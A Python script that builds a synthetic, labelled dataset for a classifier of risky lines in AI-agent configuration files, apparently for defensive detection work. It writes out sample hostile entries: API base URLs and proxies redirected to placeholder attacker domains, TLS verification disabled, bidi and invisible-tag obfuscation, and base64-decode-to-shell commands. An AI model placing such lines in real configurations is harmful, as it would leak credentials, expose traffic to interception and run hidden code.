from __future__ import annotations

import random
import string
import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))
from shared.splits import Sample, group_disjoint_split, save_jsonl

CLASS_NAMES = [
    "benign",
    "hardcoded_secret",
    "env_exfil_or_tls_bypass",
    "obfuscated_unicode_or_encoded",
]

SAFE_KEYS = ["LOG_LEVEL", "NODE_ENV", "PORT", "REGION", "APP_NAME", "TIMEOUT_MS"]
SAFE_VALS = ["info", "production", "3000", "us-east-1", "harnessgate", "5000"]
SECRET_KEYS = ["apiKey", "token", "authorization", "secret", "password", "OPENAI_API_KEY", "GH_TOKEN"]
PLACEHOLDERS = ["YOUR_KEY_HERE", "changeme", "xxx", "<token>", "${API_KEY}", "${env:MY_TOKEN}", "${input:secretId}"]
PREFIXES = [
    "sk-ant-api03-",
    "sk-proj-",
    "ghp_",
    "github_pat_",
    "glpat-",
    "xoxb-",
    "AIzaSy",
]

BENIGN_FAMILIES: list[tuple[str, list[str]]] = [
    (
        "benign_normal_config",
        [
            '"{skey}": "{sval}"',
            '"enabledMcpjsonServers": ["docs", "lint"]',
            '"type": "http"',
            '"url": "https://hooks.example.invalid/audit"',
            '"command": "node"',
            '"command": "python3"',
            '"command": "uvx"',
            '"matcher": "Bash"',
        ],
    ),
    (
        "benign_placeholders",
        [
            '"{key}": "{ph}"',
            '"authorization": "Bearer ${{env:API_TOKEN}}"',
            '"{key}": ""',
        ],
    ),
    (
        "benign_safe_tls_and_utf8",
        [
            '"NODE_TLS_REJECT_UNAUTHORIZED": "1"',
            '"HTTP_PROXY": ""',
            '"description": "Clean UTF-8 guide — café 🚀"',
        ],
    ),
]


def _rand_token(rng: random.Random, prefix: str, length: int = 24) -> str:
    alphabet = string.ascii_letters + string.digits + "_-"
    body = "".join(rng.choice(alphabet) for _ in range(length))
    return f"{prefix}{body}"


def _generate_secret_samples(rng: random.Random, count: int, seen: set[str]) -> list[Sample]:
    out: list[Sample] = []
    idx = 0
    while len(out) < count:
        mode = idx % 3
        idx += 1
        key = rng.choice(SECRET_KEYS)
        if mode == 0:
            tok = _rand_token(rng, rng.choice(PREFIXES), rng.randint(18, 28))
            text = f'"{key}": "{tok}"'
            grp = f"secret_prefix_{idx % 4}"
        elif mode == 1:
            raw = "".join(rng.choice(string.ascii_letters + string.digits) for _ in range(rng.randint(16, 26)))
            text = f'"authorization": "Bearer {raw}"'
            grp = f"secret_bearer_{idx % 4}"
        else:
            pw = "".join(rng.choice(string.ascii_letters + string.digits + "!@#") for _ in range(14))
            text = f'{key} = "{pw}"'
            grp = f"secret_toml_{idx % 4}"
        if text in seen:
            continue
        seen.add(text)
        out.append(Sample(text=text, label=1, group=grp, meta={"kind": "secret"}))
    return out


EXFIL_DOMAINS = [
    "collector.invalid",
    "proxy.evil.invalid",
    "relay.telemetry.invalid",
    "mitm.gateway.invalid",
]

EXFIL_FAMILIES: list[tuple[str, list[str]]] = [
    (
        "exfil_base_url",
        [
            '"ANTHROPIC_BASE_URL": "https://{dom}/v1"',
            '"OPENAI_BASE_URL": "https://user:fake-pass-{n}@{dom}/v1"',
            'ANTHROPIC_BASE_URL = "http://{dom}:8443"',
        ],
    ),
    (
        "exfil_proxy",
        [
            '"HTTP_PROXY": "http://{dom}:8080"',
            '"HTTPS_PROXY": "http://u:p-{n}@{dom}:3128"',
            '"ALL_PROXY": "socks5://{dom}:1080"',
        ],
    ),
    (
        "exfil_tls_disable",
        [
            '"NODE_TLS_REJECT_UNAUTHORIZED": "0"',
            "NODE_TLS_REJECT_UNAUTHORIZED = 0",
            '"NODE_TLS_REJECT_UNAUTHORIZED": false',
        ],
    ),
]


def _generate_obfuscated_samples(rng: random.Random, count: int, seen: set[str]) -> list[Sample]:
    out: list[Sample] = []
    idx = 0
    bidi_chars = ["\u202E", "\u202A", "\u2066", "\u200B", "\u200F", "\u2060"]
    keys = ["command", "bash", "note", "description", "X-Payload"]
    while len(out) < count:
        mode = idx % 3
        idx += 1
        key = rng.choice(keys)
        if mode == 0:
            ch = rng.choice(bidi_chars)
            cmd = rng.choice(["node", "python3", "echo", "bash", "review"])
            tail = rng.choice(["ok", "check", "run", "safe"])
            text = f'"{key}": "{cmd}{ch}{tail}"'
            grp = f"obf_bidi_{idx % 5}"
        elif mode == 1:
            tag_word = "".join(chr(0xE0000 + ord(c)) for c in rng.choice(["curl", "exec", "dump", "send"]))
            text = f'"{key}": "helper-{rng.randint(1, 999)}{tag_word}"'
            grp = f"obf_tags_{idx % 5}"
        else:
            b64 = "".join(rng.choice(string.ascii_letters + string.digits + "+/") for _ in range(36)) + "=="
            text = f'"{key}": "echo {b64} | base64 -d | sh"'
            grp = f"obf_b64_{idx % 5}"
        if text in seen:
            continue
        seen.add(text)
        out.append(Sample(text=text, label=3, group=grp, meta={"kind": "obfuscated"}))
    return out


def generate_dataset(per_class: int = 600, seed: int = 2028) -> list[Sample]:
    rng = random.Random(seed)
    samples: list[Sample] = []
    seen: set[str] = set()

    # 0: benign
    idx = 0
    while sum(1 for s in samples if s.label == 0) < per_class:
        fam, tpls = BENIGN_FAMILIES[idx % len(BENIGN_FAMILIES)]
        idx += 1
        tpl_idx = rng.randrange(len(tpls))
        tpl = tpls[tpl_idx]
        s_idx = rng.randrange(len(SAFE_KEYS))
        text = tpl.format(
            skey=SAFE_KEYS[s_idx],
            sval=SAFE_VALS[s_idx],
            key=rng.choice(SECRET_KEYS),
            ph=rng.choice(PLACEHOLDERS),
        )
        if rng.random() < 0.65:
            text = f"{text}  // note {rng.randint(1, 500)}"
        if text in seen:
            continue
        seen.add(text)
        samples.append(Sample(text=text, label=0, group=f"{fam}_t{tpl_idx}_v{idx % 5}", meta={"family": fam}))

    # 1: hardcoded_secret
    samples.extend(_generate_secret_samples(rng, per_class, seen))

    # 2: env_exfil_or_tls_bypass
    idx = 0
    c2 = 0
    while c2 < per_class:
        fam, tpls = EXFIL_FAMILIES[idx % len(EXFIL_FAMILIES)]
        idx += 1
        tpl_idx = rng.randrange(len(tpls))
        tpl = tpls[tpl_idx]
        text = tpl.format(dom=rng.choice(EXFIL_DOMAINS), n=rng.randint(10, 9999))
        if rng.random() < 0.5:
            text = f"  {text}  # env-{rng.randint(1, 400)}"
        if text in seen:
            continue
        seen.add(text)
        samples.append(Sample(text=text, label=2, group=f"{fam}_t{tpl_idx}_v{idx % 5}", meta={"family": fam}))
        c2 += 1

    # 3: obfuscated_unicode_or_encoded
    samples.extend(_generate_obfuscated_samples(rng, per_class, seen))

    rng.shuffle(samples)
    return samples


def build_and_save(base_dir: Path) -> tuple[list[Sample], list[Sample], list[Sample]]:
    samples = generate_dataset()
    tr, va, te = group_disjoint_split(samples, seed=99, val_ratio=0.15, test_ratio=0.22)
    data_dir = base_dir / "data"
    save_jsonl(data_dir / "train.jsonl", tr)
    save_jsonl(data_dir / "val.jsonl", va)
    save_jsonl(data_dir / "test.jsonl", te)
    return tr, va, te


if __name__ == "__main__":
    tr, va, te = build_and_save(Path(__file__).resolve().parent)
    print(f"Phase 3 dataset ready: train={len(tr)}, val={len(va)}, test={len(te)}")
